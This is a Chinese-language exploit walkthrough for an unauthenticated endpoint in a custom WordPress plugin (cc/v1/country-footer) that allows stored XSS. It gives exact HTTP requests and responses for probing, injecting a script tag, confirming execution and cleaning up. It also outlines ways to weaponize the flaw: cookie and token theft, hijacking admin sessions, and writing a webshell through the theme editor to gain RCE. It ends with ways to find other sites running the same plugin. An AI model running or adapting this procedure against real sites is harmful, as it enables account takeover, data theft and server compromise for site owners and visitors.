# WordPress 自研插件 cc/v1 country-footer 未授权写入 → 存储型 XSS

## 前置条件
- 目标为 WordPress 站点，注册了自定义 REST 命名空间 cc/v1（同一 WP 实例的 dev/tempdev 站点均可）
- 接口 POST /wp-json/cc/v1/country-footer/{country_code} 未设置任何 permission_callback，匿名可写
- 写入内容被服务端**原样拼接**进首页 `<div id="footer-XX">`：无 HTML 转义、无 CSP
- 无需任何认证；前置 Cloudflare 不构成障碍（正常 HTTPS 访问即可）

## 复现步骤
### 0) 探路由（确认命名空间在位）
GET /wp-json/ → 路由表找 "cc/v1" 命名空间（country-footer/{country_code}、fix/{country_code} 等）

### 1) 写入前对照（排除模板固有内容/缓存误报）
GET /?cb=37501 HTTP/2
Host: <dev站域名>
→ 200 响应含 `<div id="footer-US"></div>`（空）

### 2) 匿名写入探针
POST /wp-json/cc/v1/country-footer/US HTTP/2
Host: <dev站域名>
Content-Type: application/json

{"content":"<script>void 0</script>ARTEX_MARK_XSS"}

→ HTTP/2 200
{"success":true,"message":"Footer content updated and country created/updated in CMS","country_code":"US","data":{"id":"507","content_length":35,"content_preview":"void 0ARTEX_MARK_XSS","cms_data":{"term_id":9,"url":"https://<dev站域名>/pages/us/"}}}
注意：content_preview 会剥掉 script 标签本身——这是接口预览处理，**不代表存储时被清洗**，以首页渲染结果为准。

### 3) 验证渲染（关键判据）
GET /?cb=3750x<时间戳> HTTP/2
→ HTTP/2 200 响应体含：
<div id="footer-US"><script>void 0</script>ARTEX_MARK_XSS</div>
script 标签原样出现、无 &lt; 转义、无 CSP → 存储型 XSS 成立：任意美国地区访客（含 wp-admin 管理员会话）加载首页即执行攻击者 JS

### 4) 清理还原（务必做，避免污染站点）
POST /wp-json/cc/v1/fix/US HTTP/2
→ {"success":true,"message":"Country content cleaned up successfully"}
再用 POST country-footer/US {"content":"%20"}（写一个空格）将 footer 还原为空白；
复查 GET /?cb=<新随机串> 确认 footer-US 恢复为空。

## 武器化思路
- 窃取访客 Cookie / localStorage / token 并外带
- 对 wp-admin 管理员会话发起后台操作；结合站内已有的主题编辑器（theme editor）可写 webshell → 升级 RCE

## 失败时常见原因
- 404：无 cc/v1 命名空间（非同款自研插件）——先 GET /wp-json/ 列路由确认
- 401/403：该站后来补了 permission_callback
- 首页看不到注入：确认写入的 country_code 与页面上 footer-XX 对应；加 cache-bust 参数绕页面/CDN 缓存
- 只看 content_preview 判"被清洗"是误判：必须以首页渲染结果为准

## 定位同类站
GET /wp-json/ 路由表搜 "cc/v1"；或 grep 页面源码/前端 bundle 中的 country-footer。